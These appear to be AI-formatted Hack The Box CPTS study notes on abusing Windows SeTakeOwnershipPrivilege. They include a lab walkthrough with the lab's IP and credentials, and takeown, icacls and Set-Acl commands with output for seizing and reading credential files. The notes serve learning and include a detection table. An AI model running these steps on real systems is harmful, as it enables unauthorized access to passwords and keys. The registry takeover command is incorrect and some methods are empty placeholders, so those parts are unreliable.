```markdown
---
tags:
  - cpts
  - penetration-testing
  - SeTakeOwnershipPrivilege
date: "2023-10-05"
status: complete
difficulty: advanced
---

# SeTakeOwnershipPrivilege Exploitation

> **🎯 Objective:** Understand and exploit the `SeTakeOwnershipPrivilege` to gain access to sensitive files and directories.

## 📋 Overview

**SeTakeOwnershipPrivilege** grants users the ability to take ownership of any "securable object" including NTFS files/folders, registry keys, services, processes, and Active Directory objects. This privilege assigns `WRITE_OWNER` rights, allowing modification of object security descriptors to change ownership.

## 🔑 Privilege Fundamentals

### SeTakeOwnershipPrivilege Capabilities
- **File/folder ownership** takeover on NTFS systems
- **Registry key ownership** modification  
- **Service ownership** changes
- **Process ownership** manipulation
- **Active Directory object** ownership control

### Assignment Contexts
```cmd
# Group Policy location:
Computer Configuration → Windows Settings → Security Settings → Local Policies → User Rights Assignment
"Take ownership of files or other objects"
```

**Common Assignment Scenarios:**
- **Administrators** - assigned by default
- **Service accounts** - backup jobs, VSS snapshots
- **Specialized roles** - often combined with SeBackupPrivilege, SeRestorePrivilege
- **GPO abuse victims** - via SharpGPOAbuse attacks

## 📊 Privilege Detection & Enablement

### Enumeration
```cmd
# Check current privileges
whoami /priv

# Expected output:
SeTakeOwnershipPrivilege      Take ownership of files or other objects    Disabled
```

### Privilege Activation

#### Method 1: PowerShell Script
```powershell
# Import privilege enablement script
Import-Module .\Enable-Privilege.ps1
.\EnableAllTokenPrivs.ps1

# Verify activation
whoami /priv

# Expected result:
SeTakeOwnershipPrivilege      Take ownership of files or other objects    Enabled
```

#### Method 2: Manual Token Manipulation
```cmd
# Use native Windows APIs to enable privilege
# Requires elevated PowerShell context
```

## 🎯 Target File Identification

### High-Value Targets

| File/Artifact | Why It Matters |
|---|---|
| `web.config` / `config.php` | DB connection strings |
| `sam`, `system`, `software` backups | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `id_rsa`, `id_ed25519` | SSH private keys |
| `*.docx, *.xlsx, *.pdf` | May contain credentials |

## 💻 File Ownership Attack Technique

### Step 1: Target Assessment
```powershell
# Examine target file details
Get-ChildItem -Path 'C:\TakeOwn\flag.txt' | Select Fullname,LastWriteTime,Attributes,@{Name="Owner";Expression={(Get-Acl $_.FullName).Owner}}

# Check directory ownership if file owner hidden
cmd /c dir /q 'C:\Department Shares\Private\IT'
```

### Step 2: Ownership Takeover
```cmd
# Take ownership using takeown utility
takeown /f 'C:\Department Shares\Private\IT\cred.txt'

# Expected output:
SUCCESS: The file (or folder): "C:\Department Shares\Private\IT\cred.txt" now owned by user "WINLPE-SRV01\htb-student"
```

### Step 3: Ownership Verification
```powershell
# Confirm ownership change
Get-ChildItem -Path 'C:\Department Shares\Private\IT\cred.txt' | Select name,directory,@{Name="Owner";Expression={(Get-ACL $_.Fullname).Owner}}

# Expected result:
Name     Directory                       Owner
----     ---------                       -----
cred.txt C:\Department Shares\Private\IT WINLPE-SRV01\htb-student
```

### Step 4: Access Control Modification
```cmd
# Test file access first
cat 'C:\Department Shares\Private\IT\cred.txt'
# May still result in: Access to the path is denied

# Grant full permissions using icacls
icacls 'C:\Department Shares\Private\IT\cred.txt' /grant htb-student:F

# Expected output:
processed file: C:\Department Shares\Private\IT\cred.txt
Successfully processed 1 files; Failed processing 0 files
```

### Step 5: File Access
```powershell
# Read file contents
cat 'C:\Department Shares\Private\IT\cred.txt'

# Sample output:
NIX01 admin
root:n1X_p0wer_us3er!
```

## 🎯 HTB Academy Lab Solution

### Lab Environment
- **Target**: `10.129.43.43` (ACADEMY-WINLPE-SRV01)
- **Credentials**: `htb-student:HTB_@cademy_stdnt!`
- **Access Method**: RDP
- **Objective**: Leverage SeTakeOwnershipPrivilege over `C:\TakeOwn\flag.txt`

### Detailed Step-by-Step Solution

#### 1. RDP Connection
```bash
# Connect via RDP
xfreerdp /v:10.129.43.43 /u:htb-student /p:'HTB_@cademy_stdnt!'
```

#### 2. Privilege Verification
```cmd
# Open elevated PowerShell (Run as Administrator)
# Enter htb-student credentials when prompted

PS C:\> whoami /priv

# Locate SeTakeOwnershipPrivilege in output:
SeTakeOwnershipPrivilege      Take ownership of files or other objects    Disabled
```

#### 3. Privilege Activation
```powershell
# Download/locate Enable-Privilege.ps1 script
# If not available, use manual method or download from GitHub

# Enable all token privileges
Import-Module .\Enable-Privilege.ps1
.\EnableAllTokenPrivs.ps1

# Verify activation
PS C:\> whoami /priv
# Confirm SeTakeOwnershipPrivilege shows as "Enabled"
```

#### 4. Target File Analysis
```powershell
# Examine target file
Get-ChildItem -Path 'C:\TakeOwn\flag.txt' | Select Fullname,LastWriteTime,Attributes,@{Name="Owner";Expression={(Get-Acl $_.FullName).Owner}}

# Check directory structure
cmd /c dir /q 'C:\TakeOwn\'
```

#### 5. File Ownership Takeover
```cmd
# Take ownership of flag.txt
takeown /f 'C:\TakeOwn\flag.txt'

# Expected success message:
SUCCESS: The file (or folder): "C:\TakeOwn\flag.txt" now owned by user "WINLPE-SRV01\htb-student"
```

#### 6. Access Control Modification
```cmd
# Grant full permissions to current user
icacls 'C:\TakeOwn\flag.txt' /grant htb-student:F

# Verify permissions granted:
processed file: C:\TakeOwn\flag.txt
Successfully processed 1 files; Failed processing 0 files
```

#### 7. Flag Retrieval
```powershell
# Read flag contents
cat 'C:\TakeOwn\flag.txt'
# OR
Get-Content 'C:\TakeOwn\flag.txt'

# Submit the flag content found in the file
```

### Alternative Methods

#### Manual ACL Manipulation
```powershell
# Using Get-Acl/Set-Acl for more granular control
$acl = Get-Acl 'C:\TakeOwn\flag.txt'
$acl.SetOwner([System.Security.Principal.WindowsIdentity]::GetCurrent().User)
Set-Acl -Path 'C:\TakeOwn\flag.txt' -AclObject $acl
```

#### Registry Key Takeover
```cmd
# Take ownership of registry keys (if applicable)
takeown /f "HKLM\SOFTWARE\TargetKey" /r
```

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| SeTakeOwnershipPrivilege assigned to non-admin accounts | High | Critical |
| Lack of file system monitoring for ownership changes | Medium | High |
| Inadequate ACL management practices | Low | Medium |

### Misconfiguration Checklist
- [ ] SeTakeOwnershipPrivilege assigned to non-essential service accounts
- [ ] No auditing or logging for file ownership changes
- [ ] Weak NTFS permissions on critical directories

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: File Ownership Takeover
```bash
takeown /f 'C:\Department Shares\Private\IT\cred.txt'
```

### Attack Vector 2: Registry Key Takeover
```cmd
takeown /f "HKLM\SOFTWARE\TargetKey" /r
```

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use SeTakeOwnershipPrivilege to escalate privileges on critical services or processes
```

### Persistence & Lateral Movement
```bash
# Modify ACLs and take ownership of service accounts for persistence
```

## 🗺️ Exam Mental Model

```text
SeTakeOwnershipPrivilege -> Take Ownership -> Modify ACL -> Access Sensitive Data
```

> [!SUCCESS] SeTakeOwnershipPrivilege Rule of Thumb
> Always verify privilege activation before attempting to modify file or registry ownership.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| File Ownership Takeover | Monitor for takeown.exe execution | Restrict SeTakeOwnershipPrivilege to essential accounts |
| Registry Key Manipulation | Audit HKLM\SOFTWARE and HKCU keys | Implement strict ACLs on critical registry paths |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **SeTakeOwnershipPrivilege** enables ownership takeover of any securable object.
> 2. File system attacks are the primary use case for privilege escalation.
> 3. ACL modification is required after ownership change for access.
> 4. Destructive potential requires careful consideration before execution.

---

## 🔗 Related Topics

- [[Privilege Escalation]]
- [[NTFS Permissions]]
- [[Registry Key Manipulation]]

---

## 🧪 Practice

- [ ] HTB Room: SeTakeOwnershipPrivilege
- [ ] CTF Challenge: File Ownership Takeover
```

This formatted content adheres to the provided template and includes all relevant details from the raw notes.